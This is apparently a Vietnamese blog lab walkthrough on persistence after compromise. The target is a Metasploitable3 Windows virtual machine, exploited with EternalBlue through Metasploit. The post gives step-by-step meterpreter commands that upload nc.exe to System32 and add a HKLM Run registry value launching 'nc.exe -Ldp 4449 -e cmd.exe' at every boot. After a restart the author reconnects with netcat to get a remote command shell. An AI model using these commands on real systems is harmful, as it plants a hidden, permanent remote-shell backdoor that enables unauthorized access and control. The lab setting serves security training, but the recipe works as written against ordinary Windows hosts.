---
title: "LAB PE9 - TẤN CÔNG Registry để giữ kết nối vĩnh viễn sau khi thâm nhập system"
date: 2021-06-16
category: "LEGAL-HACKING"
excerpt: "File backdoor trên kali"
draft: false
---13 Tháng Sáu 2021

1:47 CH

reg -h

File backdoor trên kali

Usr/share/windows-binaries/nc.exe

upload /root/Deskptop/khoa/nc.exe c:\\\\Windows\\\\System32

reg -h

reg enumkey -k HKLM\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run

reg setval -k

HKLM\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run -v backdoor -d 'c:\\Windows\\System32\\nc.exe -Ldp 4449 -e cmd.exe'

reg queryval -k HKLM\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run -v backdoor

Qua máy metas3 kiểm tra và restat lại

Mở terminal mới

nc -h

nc -v 10.0.2.4 4449

Trong bài này chúng ta sẽ cấm backdoor để kết nối vĩnh viễn vào máy nạn nhân ở đây ví dụ metas3:

B1 chúng ta sẽ dùng file backdoor của chính kali nhé: file được lưu trong

 Usr/share/windows-binaries/nc.exe

Copy file nc.exe ra ngoài Desktop/khoa/ cho tiện thao tác:

Mở terminal lên:

Msfdb init

Msfconsole -q

msf6 > resource /root/Desktop/khoa/ms17010eternalblue.rc

![](/images/lab-pe9-tan-cong-registry-de-giu-ket-noi-vinh-vien-sau-khi-tham-nhap-system-anh.png)

Trong giao diện merterpreter tiến hành upload file backdoor lên server metas 3:

meterpreter > upload /root/Desktop/khoa/nc.exe c:\\\\Windows\\\\System32

![](/images/lab-pe9-tan-cong-registry-de-giu-ket-noi-vinh-vien-sau-khi-tham-nhap-system-anh-1.png)

Bước tiếp theo set giá trị vào regedit:

meterpreter > reg enumkey -k HKLM\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run

![](/images/lab-pe9-tan-cong-registry-de-giu-ket-noi-vinh-vien-sau-khi-tham-nhap-system-anh-2.png)

Okay đã set thành công, chúng ta còn set thêm giá trị nữa:

meterpreter > reg setval -k HKLM\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run -v backdoor -d 'c:\\Windows\\System32\\nc.exe -Ldp 4449 -e cmd.exe'

![](/images/lab-pe9-tan-cong-registry-de-giu-ket-noi-vinh-vien-sau-khi-tham-nhap-system-anh-3.png)

Dùng lệnh để kiểm tra lại:

meterpreter > reg queryval -k HKLM\\\\Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run -v backdoor

![](/images/lab-pe9-tan-cong-registry-de-giu-ket-noi-vinh-vien-sau-khi-tham-nhap-system-anh-4.png)

Chúng ta có thể tìm giá trị trên máy metas3 :

Runà regedit KEY\_LOCAL\_MACHINE\\SOFTWARE\\Microsoft\\Windows\\Run

![](/images/lab-pe9-tan-cong-registry-de-giu-ket-noi-vinh-vien-sau-khi-tham-nhap-system-anh-5.png)

Sau khi kiểm tra thành công chúng ta restart lại máy metas3, đợi điều kì diệu:

![](/images/lab-pe9-tan-cong-registry-de-giu-ket-noi-vinh-vien-sau-khi-tham-nhap-system-anh-6.png)

Lập tức máy kali mất kết nối. Kaka chúng ta đợi máy metas3 khởi động lại xong chúng ta mở một terminal mới.

nc -h

![](/images/lab-pe9-tan-cong-registry-de-giu-ket-noi-vinh-vien-sau-khi-tham-nhap-system-anh-7.png)

\# nc -v 10.0.2.6 4449

![](/images/lab-pe9-tan-cong-registry-de-giu-ket-noi-vinh-vien-sau-khi-tham-nhap-system-anh-8.png)

![](/images/lab-pe9-tan-cong-registry-de-giu-ket-noi-vinh-vien-sau-khi-tham-nhap-system-anh-9.png)

Okay hết sức nguy hại phải không. Bài đế đây kết thúc, trong bài tiếp theo chúng ta cùng nhau tìm hiểu keylogging nhé.
